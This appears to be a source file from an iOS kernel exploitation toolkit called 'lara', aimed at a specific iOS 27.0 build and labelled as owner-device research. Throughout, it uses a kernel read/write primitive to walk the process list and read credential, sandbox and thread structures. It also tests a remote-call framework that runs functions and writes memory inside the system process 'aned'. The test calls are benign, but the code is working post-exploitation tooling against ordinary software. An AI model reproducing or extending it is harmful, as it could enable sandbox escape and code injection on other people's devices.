#include "LaraKRW_prefix.h"
// RemoteCall port device probe/test for lara (iOS 27.0 RC 24A435, iPhone17,5).
// Owner device only; research/coordinated disclosure.
#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <dlfcn.h>
#import <unistd.h>
#import <pthread.h>
#import "rctest.h"
#import "krw_bridge.h"
#import "libkrw.h"
#import "lk_offsets.h"
#import "offsets_profile.h"
#import "lk_utils.h"
#import "TaskRop/lk_RemoteCall.h"
#import "TaskRop/lk_vm.h"

static uint64_t rcpac39(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}
static int rckptr(uint64_t v) {
    return lara_profile_is_kptr(v) ? 1 : 0;
}
static uint64_t rc_allproc_sym(void) {
    return ksym("allproc");
}
static uint64_t rc_allproc_head(void) {
    uint64_t ap = rc_allproc_sym();
    return ap ? ds_kread64(ap) : 0;
}
static void rcprint_ptr(const char *label, uint64_t raw) {
    printf("[rcprobe] %-28s raw=0x%llx pac39=0x%llx kptr=%d\n",
           label, (unsigned long long)raw, (unsigned long long)rcpac39(raw), rckptr(rcpac39(raw)));
    fflush(stdout);
}
static void rcprint_thread(const char *tag, uint64_t thread) {
    if (!thread) { printf("[rcprobe] %s thread=0\n", tag); return; }
    uint64_t tro_raw = ds_kread64(thread + off_thread_t_tro);
    uint64_t tro = rcpac39(tro_raw);
    if (!rckptr(tro)) tro = tro_raw;
    uint64_t tro_task_raw = rckptr(tro) ? ds_kread64(tro + off_thread_ro_tro_task) : 0;
    uint32_t ctid = ds_kread32(thread + off_thread_ctid);
    uint16_t opts = ds_kread16(thread + off_thread_options);
    uint64_t kstack = thread_get_kstackptr(thread);
    uint64_t rop = ds_kread64(thread + off_thread_machine_rop_pid);
    uint64_t jop = ds_kread64(thread + off_thread_machine_jop_pid);
    uint32_t ast = ds_kread32(thread + off_thread_ast);
    printf("[rcprobe] %s thread=0x%llx tro_raw=0x%llx tro=0x%llx tro_task_raw=0x%llx tro_task_pac=0x%llx ctid=0x%x opts=0x%x kstack=0x%llx rop=0x%llx jop=0x%llx ast=0x%x\n",
           tag, (unsigned long long)thread, (unsigned long long)tro_raw, (unsigned long long)tro,
           (unsigned long long)tro_task_raw, (unsigned long long)rcpac39(tro_task_raw),
           ctid, opts, (unsigned long long)kstack, (unsigned long long)rop, (unsigned long long)jop, ast);
    fflush(stdout);
}

static void rcdump_qwords(const char *tag, uint64_t base, uint64_t start, uint64_t end) {
    printf("[rcdump] %s base=0x%llx range=0x%llx..0x%llx\n", tag, (unsigned long long)base,
           (unsigned long long)start, (unsigned long long)end);
    for (uint64_t off=start; off<end; off+=8) {
        uint64_t v=0; kread64(base+off,&v);
        printf("[rcdump] %s +0x%03llx = 0x%016llx%s\n", tag, (unsigned long long)off,
               (unsigned long long)v, rckptr(v) ? " <kptr>" : "");
    }
    fflush(stdout);
}

int lara_rcprobe(void) {
    printf("[rcprobe] slide=0x%llx kbase=0x%llx our_proc=0x%llx our_task=0x%llx pid=%d\n",
           (unsigned long long)ds_get_kernel_slide(), (unsigned long long)ds_get_kernel_base(),
           (unsigned long long)ds_get_our_proc(), (unsigned long long)ds_get_our_task(), getpid());
    printf("[rcprobe] offs proc_ro=0x%x pr_task=0x%x pid=0x%x name=0x%x ucred=0x%x label=0x%x task_threads=0x%x itk=0x%x task_map=0x%x exc_guard=0x%x\n",
           off_proc_p_proc_ro, off_proc_ro_pr_task, off_proc_p_pid, off_proc_p_name,
           off_proc_ro_p_ucred, off_ucred_cr_label, off_task_threads_next, off_task_itk_space,
           off_task_map, off_task_task_exc_guard);
    printf("[rcprobe] offs thread t_tro=0x%x ro_task=0x%x ctid=0x%x opts=0x%x kstack=0x%x rop=0x%x jop=0x%x ast=0x%x next=0x%x mach_exc_code=0x%x\n",
           off_thread_t_tro, off_thread_ro_tro_task, off_thread_ctid, off_thread_options,
           off_thread_machine_kstackptr, off_thread_machine_rop_pid, off_thread_machine_jop_pid,
           off_thread_ast, off_thread_task_threads_next, off_thread_mach_exc_info_code);
    printf("[rcprobe] misc t1sz_boot=0x%llx smr_base=0x%llx pac_mask=0x%llx sizeof_ipc_entry=0x%x ipc_table=0x%x ipc_entry_obj=0x%x ipc_port_kobj=0x%x arm_sp=0x%x\n",
           (unsigned long long)t1sz_boot, (unsigned long long)smr_base, (unsigned long long)pac_mask,
           sizeof_ipc_entry, off_ipc_space_is_table, off_ipc_entry_ie_object, off_ipc_port_ip_kobject,
           off_arm_kernel_saved_state_sp);
    fflush(stdout);

    uint64_t proc = ds_get_our_proc();
    if (!rckptr(proc)) { printf("[rcprobe] ABORT our proc invalid\n"); return -1; }
    uint32_t mypid = ds_kread32(proc + off_proc_p_pid);
    uint64_t raw_proc_ro = ds_kread64(proc + off_proc_p_proc_ro);
    uint64_t proc_ro = rcpac39(raw_proc_ro);
    uint64_t raw_task = rckptr(proc_ro) ? ds_kread64(proc_ro + off_proc_ro_pr_task) : 0;
    uint64_t task = rcpac39(raw_task);
    uint64_t raw_ucred = rckptr(proc_ro) ? ds_kread64(proc_ro + off_proc_ro_p_ucred) : 0;
    uint64_t ucred = rcpac39(raw_ucred);
    uint64_t raw_label = rckptr(ucred) ? ds_kread64(ucred + off_ucred_cr_label) : 0;
    uint64_t label = rcpac39(raw_label);
    uint64_t raw_sandbox = rckptr(label) ? ds_kread64(label + off_label_l_perpolicy_sandbox) : 0;
    uint64_t sandbox = rcpac39(raw_sandbox);
    uint64_t raw_extset = rckptr(sandbox) ? ds_kread64(sandbox + off_label_l_perpolicy_sandbox) : 0;
    uint64_t extset = rcpac39(raw_extset);
    uint64_t raw_vmmap = rckptr(task) ? ds_kread64(task + off_task_map) : 0;
    uint64_t vmmap = rcpac39(raw_vmmap);
    uint64_t raw_itk = rckptr(task) ? ds_kread64(task + off_task_itk_space) : 0;
    uint64_t itk = rcpac39(raw_itk);
    uint64_t thread_raw = rckptr(task) ? ds_kread64(task + off_task_threads_next) : 0;
    uint32_t excguard = rckptr(task) ? ds_kread32(task + off_task_task_exc_guard) : 0;
    printf("[rcprobe] our pid=%u(expect %d) proc_ro_raw=0x%llx proc_ro=0x%llx task_raw=0x%llx task=0x%llx(expect 0x%llx)\n",
           mypid, getpid(), (unsigned long long)raw_proc_ro, (unsigned long long)proc_ro,
           (unsigned long long)raw_task, (unsigned long long)task, (unsigned long long)ds_get_our_task());
    printf("[rcprobe] ucred_raw=0x%llx ucred=0x%llx label=0x%llx sandbox=0x%llx ext_set=0x%llx\n",
           (unsigned long long)raw_ucred,(unsigned long long)ucred,(unsigned long long)label,
           (unsigned long long)sandbox,(unsigned long long)extset);
    printf("[rcprobe] vm_map_raw=0x%llx vm_map=0x%llx itk_raw=0x%llx itk=0x%llx exc_guard=0x%x first_thread_raw=0x%llx first_thread_pac=0x%llx\n",
           (unsigned long long)raw_vmmap,(unsigned long long)vmmap,(unsigned long long)raw_itk,
           (unsigned long long)itk, excguard, (unsigned long long)thread_raw, (unsigned long long)rcpac39(thread_raw));
    fflush(stdout);
    uint64_t first_thread = rckptr(thread_raw) ? thread_raw : rcpac39(thread_raw);
    rcprint_thread("self", first_thread);
    rcdump_qwords("proc", proc, 0, 0x80);
    rcdump_qwords("task", task, 0, 0x100);
    rcdump_qwords("task2", task, 0x2f0, 0x330);
    rcdump_qwords("task3", task, 0x5c0, 0x620);
    if (rckptr(first_thread)) {
        rcdump_qwords("thread", first_thread, 0, 0x500);
    }

    uint64_t kp_sym = ksym("kernproc");
    uint64_t kernproc = kp_sym ? ds_kread64(kp_sym) : 0;
    printf("[rcprobe] kernproc_sym=0x%llx kernproc=0x%llx pac=0x%llx kptr=%d\n",
           (unsigned long long)kp_sym,(unsigned long long)kernproc,
           (unsigned long long)rcpac39(kernproc),rckptr(rcpac39(kernproc)));
    if (rckptr(rcpac39(kernproc))) {
        uint64_t kp = rcpac39(kernproc);
        for (uint64_t off=0; off<0x200; off+=8) {
            uint64_t v = ds_kread64(kp + off);
            if (!rckptr(v)) continue;
            uint32_t vpid = ds_kread32(v + off_proc_p_pid);
            char vnm[33] = {0}; ds_kread(v + off_proc_p_name, vnm, 32); vnm[32]=0;
            int printable = 1;
            for (int i=0;i<32 && vnm[i];i++) if (vnm[i]<0x20 || vnm[i]>0x7e) { printable=0; break; }
            printf("[rcprobe] kernproc+0x%llx -> 0x%llx pid=%u name='%s' printable=%d\n",
                   (unsigned long long)off,(unsigned long long)v,vpid,vnm,printable);
        }
    }
    fflush(stdout);
    // Walk allproc from its LIST_HEAD (newest -> oldest) via p_list.le_next (+0x0).
    uint64_t ap_sym = rc_allproc_sym();
    uint64_t p = rc_allproc_head();
    printf("[rcprobe] allproc_sym=0x%llx allproc_head=0x%llx\n",
           (unsigned long long)ap_sym, (unsigned long long)p);
    for (int i=0; i<8 && rckptr(p); i++) {
        uint32_t pid = ds_kread32(p + off_proc_p_pid);
        char nm[33] = {0};
        ds_kread(p + off_proc_p_name, nm, 32);
        nm[32] = 0;
        printf("[rcprobe] proc[%d]=0x%llx pid=%u name='%s'\n", i, (unsigned long long)p, pid, nm);
        uint64_t nxt = rcpac39(ds_kread64(p + off_proc_p_list_le_next));
        if (!rckptr(nxt) || nxt == p) break;
        p = nxt;
    }
    fflush(stdout);

    uint64_t aned = proc_find_by_name("aned");
    printf("[rcprobe] proc_find_by_name('aned')=0x%llx\n", (unsigned long long)aned);
    if (rckptr(aned)) {
        uint32_t apid = ds_kread32(aned + off_proc_p_pid);
        uint64_t a_proc_ro = rcpac39(ds_kread64(aned + off_proc_p_proc_ro));
        uint64_t a_task = rckptr(a_proc_ro) ? rcpac39(ds_kread64(a_proc_ro + off_proc_ro_pr_task)) : 0;
        uint64_t a_thr_raw = rckptr(a_task) ? ds_kread64(a_task + off_task_threads_next) : 0;
        uint64_t a_thr = rckptr(a_thr_raw) ? a_thr_raw : rcpac39(a_thr_raw);
        printf("[rcprobe] aned pid=%u proc=0x%llx proc_ro=0x%llx task=0x%llx first_thread=0x%llx\n",
               apid,(unsigned long long)aned,(unsigned long long)a_proc_ro,
               (unsigned long long)a_task,(unsigned long long)a_thr);
        rcprint_thread("aned", a_thr);
        fflush(stdout);
    }
    return 0;
}

int lara_rctest(const char *process) {
    if (!process || !process[0]) process = "aned";
    uint64_t selfproc = ds_get_our_proc();
    uint64_t selftask = ds_get_our_task();
    uint32_t selfpid = rckptr(selfproc) ? ds_kread32(selfproc + off_proc_p_pid) : 0;
    printf("[rctest] START target=%s slide=0x%llx kbase=0x%llx our_proc=0x%llx our_task=0x%llx pid=%u(getpid=%d) loads=%d\n",
           process, (unsigned long long)ds_get_kernel_slide(), (unsigned long long)ds_get_kernel_base(),
           (unsigned long long)selfproc, (unsigned long long)selftask,
           selfpid, getpid(), ds_krw_load_count());
    fflush(stdout);
    if (!rckptr(selfproc) || !rckptr(selftask) || selfpid != (uint32_t)getpid()) {
        printf("[rctest] self proc/task/pid mismatch; aborting (stale process?)\n");
        fflush(stdout);
        return -1;
    }
    uint64_t tproc = proc_find_by_name(process);
    if (!rckptr(tproc)) { printf("[rctest] target proc '%s' not found\n", process); return -2; }
    uint32_t tpid = ds_kread32(tproc + off_proc_p_pid);
    printf("[rctest] target '%s' proc=0x%llx pid=%u loads=%d\n", process,
           (unsigned long long)tproc, tpid, ds_krw_load_count());
    fflush(stdout);

    NSString *procName = [NSString stringWithUTF8String:process];
    RemoteCall *rc = [[RemoteCall alloc] initWithProcess:procName useMigFilterBypass:NO];
    printf("[rctest] RemoteCall init %s lastInitError=%s\n", rc ? "OK" : "NIL",
           RemoteCall.lastInitError ? RemoteCall.lastInitError.UTF8String : "none");
    fflush(stdout);
    if (!rc) return -3;

    uint64_t zargs[1] = {0};
    uint64_t ret = [rc doRemoteCallStableWithTimeout:100 functionName:(char *)"getpid"
                                      functionPointer:(void *)getpid args:zargs argCount:0];
    printf("[rctest] remote getpid ret=0x%llx (%llu) target_pid=%u match=%d\n",
           (unsigned long long)ret, (unsigned long long)ret, tpid, ret == (uint64_t)tpid);
    fflush(stdout);

    int ok = (ret == (uint64_t)tpid) ? 0 : -4;
    if (ok == 0) {
        uint64_t margs[6] = {0, 0x4000, VM_PROT_READ|VM_PROT_WRITE, MAP_PRIVATE|MAP_ANON, (uint64_t)-1, 0};
        uint64_t mem = [rc doRemoteCallStableWithTimeout:100 functionName:(char *)"mmap"
                                          functionPointer:(void *)mmap args:margs argCount:6];
        printf("[rctest] remote mmap ret=0x%llx\n", (unsigned long long)mem); fflush(stdout);
        if (mem && mem != UINT64_MAX) {
            BOOL wr = [rc remote_write64:mem value:0x4141414141414141ULL];
            uint64_t rd = [rc remoteRead64From:mem];
            printf("[rctest] remote_write64 wr=%d remoteRead64=0x%llx match=%d\n",
                   wr, (unsigned long long)rd, rd == 0x4141414141414141ULL);
            fflush(stdout);
            uint64_t uargs[2] = {mem, 0x4000};
            [rc doRemoteCallStableWithTimeout:100 functionName:(char *)"munmap"
                               functionPointer:(void *)munmap args:uargs argCount:2];
        } else {
            printf("[rctest] remote mmap failed\n");
        }
    }
    [rc destroyRemoteCall];
    printf("[rctest] done ok=%d\n", ok); fflush(stdout);
    krw_fini();
    return ok;
}

int lara_rcdump2(void) {
    uint64_t proc = ds_get_our_proc();
    uint64_t task = ds_get_our_task();
    uint64_t thread = rckptr(task) ? ds_kread64(task + off_task_threads_next) : 0;
    printf("[rcdump2] proc=0x%llx task=0x%llx first_thread=0x%llx\n",
           (unsigned long long)proc,(unsigned long long)task,(unsigned long long)thread);
    fflush(stdout);

    // 1) allproc walk: head from allproc symbol, next = p_list.le_next (+0x0).
    uint64_t ap_sym = rc_allproc_sym();
    uint64_t ap = rc_allproc_head();
    printf("[rcdump2] allproc_sym=0x%llx allproc_head=0x%llx\n",
           (unsigned long long)ap_sym,(unsigned long long)ap);
    uint64_t aned = 0, self_in_list = 0;
    uint64_t p = ap;
    int count = 0;
    for (int i=0;i<512 && rckptr(p);i++) {
        uint32_t pid = ds_kread32(p + off_proc_p_pid);
        char nm[33]={0}; ds_kread(p + off_proc_p_name, nm, 32); nm[32]=0;
        if (i<40 || pid == (uint32_t)getpid() || strcmp(nm,"aned")==0)
            printf("[rcdump2] proc[%d]=0x%llx pid=%u name='%s'\n",i,(unsigned long long)p,pid,nm);
        if (strcmp(nm,"aned")==0) aned=p;
        if (pid == (uint32_t)getpid()) self_in_list=p;
        count++;
        uint64_t nxt = rcpac39(ds_kread64(p + off_proc_p_list_le_next));
        if (!rckptr(nxt) || nxt==p) { printf("[rcdump2] proc list end at %d next=0x%llx\n",i,(unsigned long long)nxt); break; }
        p = nxt;
    }
    printf("[rcdump2] proc_count=%d self=0x%llx self_in_list=0x%llx aned=0x%llx\n",
           count,(unsigned long long)proc,(unsigned long long)self_in_list,(unsigned long long)aned);
    if (rckptr(aned)) {
        uint32_t apid=ds_kread32(aned+off_proc_p_pid);
        uint64_t apro=rcpac39(ds_kread64(aned+off_proc_p_proc_ro));
        uint64_t atask=rckptr(apro)?rcpac39(ds_kread64(apro+off_proc_ro_pr_task)):0;
        uint64_t athr=rckptr(atask)?ds_kread64(atask+off_task_threads_next):0;
        printf("[rcdump2] aned pid=%u proc_ro=0x%llx task=0x%llx thread=0x%llx\n",
               apid,(unsigned long long)apro,(unsigned long long)atask,(unsigned long long)athr);
    }
    fflush(stdout);

    // 2) thread field validation using corrected 27.0 offsets.
    if (rckptr(thread)) {
        uint64_t tro = ds_kread64(thread + off_thread_t_tro);
        printf("[rcdump2] thread t_tro=0x%llx ctid=0x%x options=0x%x ast=0x%x mutex=0x%x\n",
               (unsigned long long)tro,
               ds_kread32(thread + off_thread_ctid),
               ds_kread16(thread + off_thread_options),
               ds_kread32(thread + off_thread_ast),
               ds_kread32(thread + off_thread_mutex_lck_mtx_data));
        if (rckptr(tro)) {
            printf("[rcdump2] tro tro_proc=0x%llx tro_task=0x%llx\n",
                   (unsigned long long)ds_kread64(tro + off_thread_ro_tro_proc),
                   (unsigned long long)ds_kread64(tro + off_thread_ro_tro_task));
        }
        uint64_t kstack = thread_get_kstackptr(thread);
        printf("[rcdump2] kstackptr=0x%llx kernelSP=0x%llx upcb=0x%llx rop=0x%llx jop=0x%llx\n",
               (unsigned long long)kstack,
               rckptr(kstack) ? (unsigned long long)ds_kread64(kstack + off_arm_kernel_saved_state_sp) : 0ULL,
               (unsigned long long)rcpac39(ds_kread64(thread + off_thread_machine_upcb)),
               (unsigned long long)ds_kread64(thread + off_thread_machine_rop_pid),
               (unsigned long long)ds_kread64(thread + off_thread_machine_jop_pid));
    }
    fflush(stdout);
    return 0;
}

static int rc_fast_kr64(uint64_t addr, uint64_t *out) {
    for (int i=0;i<12;i++) {
        uint64_t v=0;
        if (kread64(addr,&v)==0) { if(out) *out=v; return 0; }
        usleep(500);
    }
    return -1;
}

int lara_rcdump3(void) {
    uint64_t proc = ds_get_our_proc();
    uint64_t task = ds_get_our_task();
    uint64_t thread = rckptr(task) ? ds_kread64(task + off_task_threads_next) : 0;
    uint32_t mypid = rckptr(proc) ? ds_kread32(proc + off_proc_p_pid) : 0;
    char myname[33]={0}; if (rckptr(proc)) ds_kread(proc+off_proc_p_name,myname,32);
    printf("[rcdump3] mypid=%u name='%s' proc=0x%llx task=0x%llx thread=0x%llx\n",
           mypid,myname,(unsigned long long)proc,(unsigned long long)task,(unsigned long long)thread);
    printf("[rcdump3] offs: allproc=0x%llx t_tro=0x%x ctid=0x%x opts=0x%x ast=0x%x mutex=0x%x kstack=0x%x rop=0x%x jop=0x%x next=0x%x exc_guard=0x%x ipc_table=0x%x entry=0x%x kobj=0x%x\n",
           (unsigned long long)ksym("allproc"),
           off_thread_t_tro, off_thread_ctid, off_thread_options, off_thread_ast,
           off_thread_mutex_lck_mtx_data, off_thread_machine_kstackptr,
           off_thread_machine_rop_pid, off_thread_machine_jop_pid,
           off_thread_task_threads_next, off_task_task_exc_guard,
           off_ipc_space_is_table, sizeof_ipc_entry, off_ipc_port_ip_kobject);
    fflush(stdout);

    // 1) allproc walk: head from allproc symbol, next = p_list.le_next (+0x0).
    uint64_t ap_sym = rc_allproc_sym();
    uint64_t ap = rc_allproc_head();
    printf("[rcdump3] allproc_sym=0x%llx allproc_head=0x%llx head_prev=0x%llx\n",
           (unsigned long long)ap_sym,(unsigned long long)ap,
           rckptr(ap)?(unsigned long long)ds_kread64(ap+off_proc_p_list_le_prev):0ULL);
    uint64_t p = ap, self_in_list = 0, aned = 0, launchd = 0;
    int count = 0; uint32_t tail_pid=0; char tail_name[33]={0}; uint64_t tail_p=0;
    for (int i=0;i<1024 && rckptr(p);i++) {
        uint64_t q1=0,q2=0;
        uint64_t nbase = p + (off_proc_p_name & ~7ULL);
        uint64_t noff = off_proc_p_name & 7ULL;
        for (int tr=0; tr<8; tr++) {
            if (rc_fast_kr64(nbase,&q1)==0) break;
            usleep(500);
        }
        char nm8[9]={0};
        memcpy(nm8, ((uint8_t*)&q1)+noff, (size_t)(8-noff));
        int need_q2 = (i<10) || memcmp(nm8,"ane",3)==0 || memcmp(nm8,"lau",3)==0 ||
                      memcmp(nm8,"lar",3)==0 || memcmp(nm8,"ker",3)==0;
        if (need_q2) {
            for (int tr=0; tr<8; tr++) {
                if (rc_fast_kr64(nbase+8,&q2)==0) break;
                usleep(500);
            }
            memcpy(nm8+(8-noff), &q2, (size_t)noff);
        }
        if (i<10) {
            uint64_t pv=0; rc_fast_kr64(p+off_proc_p_pid,&pv);
            printf("[rcdump3] proc[%d]=0x%llx pid=%u name='%s'\n",i,(unsigned long long)p,(uint32_t)pv,nm8);
        }
        if (strcmp(nm8,"aned")==0) aned=p;
        if (strcmp(nm8,"launchd")==0) launchd=p;
        if (p==proc) self_in_list=p;
        tail_p=p; snprintf(tail_name,sizeof(tail_name),"%s",nm8);
        count++;
        uint64_t raw_next=0, nxt=0; int got_next=0;
        for (int tr=0; tr<16; tr++) {
            if (rc_fast_kr64(p+off_proc_p_list_le_next,&raw_next)!=0) { usleep(500); continue; }
            nxt = rcpac39(raw_next);
            if (rckptr(nxt)) { got_next=1; break; }
            if (raw_next==0) { got_next=1; break; }
            usleep(500);
        }
        if (!got_next) {
            printf("[rcdump3] allproc next read FAILED at i=%d p=0x%llx raw=0x%llx\n",
                   i,(unsigned long long)p,(unsigned long long)raw_next);
            break;
        }
        if (!rckptr(nxt) || nxt==p) { printf("[rcdump3] allproc end at %d nxt=0x%llx\n",i,(unsigned long long)nxt); break; }
        p=nxt;
    }
    { uint64_t pv=0; if (tail_p) rc_fast_kr64(tail_p+off_proc_p_pid,&pv); tail_pid=(uint32_t)pv; }
    printf("[rcdump3] allproc_count=%d self_in_list=0x%llx aned=0x%llx launchd=0x%llx tail=0x%llx pid=%u name='%s'\n",
           count,(unsigned long long)self_in_list,(unsigned long long)aned,(unsigned long long)launchd,
           (unsigned long long)tail_p,tail_pid,tail_name);
    if (rckptr(aned)) {
        uint64_t apro = ds_kread64(aned + off_proc_p_proc_ro);
        uint64_t atask = rckptr(apro) ? ds_kread64(apro + off_proc_ro_pr_task) : 0;
        uint64_t at = rckptr(atask) ? ds_kread64(atask + off_task_threads_next) : 0;
        printf("[rcdump3] aned proc_ro=0x%llx task=0x%llx first_thread=0x%llx exc_guard=0x%x\n",
               (unsigned long long)apro, (unsigned long long)atask,
               (unsigned long long)at,
               rckptr(atask) ? ds_kread32(atask + off_task_task_exc_guard) : 0);
        for (int i=0;i<8 && rckptr(at);i++) {
            uint64_t ks = thread_get_kstackptr(at);
            printf("[rcdump3] aned thr[%d]=0x%llx kstack=0x%llx tro=0x%llx\n",
                   i, (unsigned long long)at, (unsigned long long)ks,
                   (unsigned long long)ds_kread64(at+off_thread_t_tro));
            uint64_t nx = ds_kread64(at + off_thread_task_threads_next);
            if (!rckptr(nx) || nx == at || nx == atask + off_task_threads_next) break;
            at = nx;
        }
    }
    fflush(stdout);

    // 2) thread list walk from task->threads (task+0x50) via thread->task_threads.next (+0x408).
    uint64_t first = rckptr(task) ? ds_kread64(task + off_task_threads_next) : 0;
    uint64_t t = first;
    printf("[rcdump3] task->threads=0x%llx\n",(unsigned long long)first);
    for (int i=0;i<16 && rckptr(t);i++) {
        uint64_t tro=ds_kread64(t+off_thread_t_tro);
        uint64_t prev=ds_kread64(t+off_thread_task_threads_next+8);
        printf("[rcdump3] thr[%d]=0x%llx tro=0x%llx tro_task=0x%llx ctid=0x%x opts=0x%x ast=0x%x mutex=0x%x prev=0x%llx\n",
               i,(unsigned long long)t,(unsigned long long)tro,
               rckptr(tro)?(unsigned long long)ds_kread64(tro+off_thread_ro_tro_task):0ULL,
               ds_kread32(t+off_thread_ctid),ds_kread16(t+off_thread_options),
               ds_kread32(t+off_thread_ast),ds_kread32(t+off_thread_mutex_lck_mtx_data),
               (unsigned long long)prev);
        if (i==0 && prev != task + off_task_threads_next)
            printf("[rcdump3] WARN first thread prev=0x%llx expected task+0x50=0x%llx\n",
                   (unsigned long long)prev,(unsigned long long)(task+off_task_threads_next));
        uint64_t nxt=ds_kread64(t+off_thread_task_threads_next);
        if (!rckptr(nxt) || nxt==t || nxt==task+off_task_threads_next) { printf("[rcdump3] thread list end at %d nxt=0x%llx\n",i,(unsigned long long)nxt); break; }
        t=nxt;
    }
    fflush(stdout);

    // 3) self thread detail
    if (rckptr(thread)) {
        uint64_t tro=ds_kread64(thread+off_thread_t_tro);
        uint64_t kstack=thread_get_kstackptr(thread);
        printf("[rcdump3] self thr t_tro=0x%llx tro_proc=0x%llx tro_task=0x%llx\n",
               (unsigned long long)tro,
               rckptr(tro)?(unsigned long long)ds_kread64(tro+off_thread_ro_tro_proc):0ULL,
               rckptr(tro)?(unsigned long long)ds_kread64(tro+off_thread_ro_tro_task):0ULL);
        printf("[rcdump3] self thr ctid=0x%x opts=0x%x ast=0x%x mutex=0x%x kstack=0x%llx kernelSP=0x%llx upcb=0x%llx rop=0x%llx jop=0x%llx\n",
               ds_kread32(thread+off_thread_ctid),ds_kread16(thread+off_thread_options),
               ds_kread32(thread+off_thread_ast),ds_kread32(thread+off_thread_mutex_lck_mtx_data),
               (unsigned long long)kstack,
               rckptr(kstack)?(unsigned long long)ds_kread64(kstack+off_arm_kernel_saved_state_sp):0ULL,
               (unsigned long long)ds_kread64(thread+off_thread_machine_upcb),
               (unsigned long long)ds_kread64(thread+off_thread_machine_rop_pid),
               (unsigned long long)ds_kread64(thread+off_thread_machine_jop_pid));
        printf("[rcdump3] self thr cpu=0x%llx ctx=0x%llx flags=0x%llx\n",
               (unsigned long long)ds_kread64(thread + gProfileExtra.thread_machine_cpudatap),
               (unsigned long long)ds_kread64(thread + gProfileExtra.thread_machine_cpudatap - 8),
               (unsigned long long)ds_kread64(thread + gProfileExtra.thread_jop_flags));
        printf("[rcdump3] self task exc_guard=0x%x mach_exc os_reason=0x%x type=0x%x code=0x%llx\n",
               ds_kread32(task+off_task_task_exc_guard),
               ds_kread32(thread+off_thread_mach_exc_info_os_reason),
               ds_kread32(thread+off_thread_mach_exc_info_exception_type),
               (unsigned long long)ds_kread64(thread+off_thread_mach_exc_info_code));
    }
    fflush(stdout);

    // 4) suspended dummy thread: IPC lookup + ctid/rop/jop/kstack checks
    pthread_t dthr=NULL;
    int derr=pthread_create_suspended_np(&dthr,NULL,(void *(*)(void *))getpid,NULL);
    printf("[rcdump3] pthread_create_suspended_np err=%d pthread=%p\n",derr,(void*)dthr);
    if (derr==0 && dthr) {
        mach_port_t dm=pthread_mach_thread_np(dthr);
        uint64_t daddr=task_get_ipc_port_kobject(task_self(),dm);
        printf("[rcdump3] dummy mach=0x%x kaddr=0x%llx\n",dm,(unsigned long long)daddr);
        if (rckptr(daddr)) {
            uint64_t dtro=ds_kread64(daddr+off_thread_t_tro);
            uint64_t dks=thread_get_kstackptr(daddr);
            printf("[rcdump3] dummy tro=0x%llx tro_task=0x%llx ctid=0x%x opts=0x%x ast=0x%x kstack=0x%llx kernelSP=0x%llx upcb=0x%llx rop=0x%llx jop=0x%llx\n",
                   (unsigned long long)dtro,
                   rckptr(dtro)?(unsigned long long)ds_kread64(dtro+off_thread_ro_tro_task):0ULL,
                   ds_kread32(daddr+off_thread_ctid),ds_kread16(daddr+off_thread_options),
                   ds_kread32(daddr+off_thread_ast),
                   (unsigned long long)dks,
                   rckptr(dks)?(unsigned long long)ds_kread64(dks+off_arm_kernel_saved_state_sp):0ULL,
                   (unsigned long long)rcpac39(ds_kread64(daddr+off_thread_machine_upcb)),
                   (unsigned long long)ds_kread64(daddr+off_thread_machine_rop_pid),
                   (unsigned long long)ds_kread64(daddr+off_thread_machine_jop_pid));
            printf("[rcdump3] dummy raw kstack=0x%llx upcb=0x%llx context=0x%llx\n",
                   (unsigned long long)ds_kread64(daddr+off_thread_machine_kstackptr),
                   (unsigned long long)ds_kread64(daddr+off_thread_machine_upcb),
                   (unsigned long long)ds_kread64(daddr+off_thread_machine_contextdata));
            printf("[rcdump3] dummy task_threads next=0x%llx prev=0x%llx (expect prev 0x%llx)\n",
                   (unsigned long long)ds_kread64(daddr+off_thread_task_threads_next),
                   (unsigned long long)ds_kread64(daddr+off_thread_task_threads_next+8),
                   (unsigned long long)(task+off_task_threads_next));
        }
        pthread_cancel(dthr);
    }
    lara_profile_selftest();
    fflush(stdout);
    krw_fini();
    return 0;
}
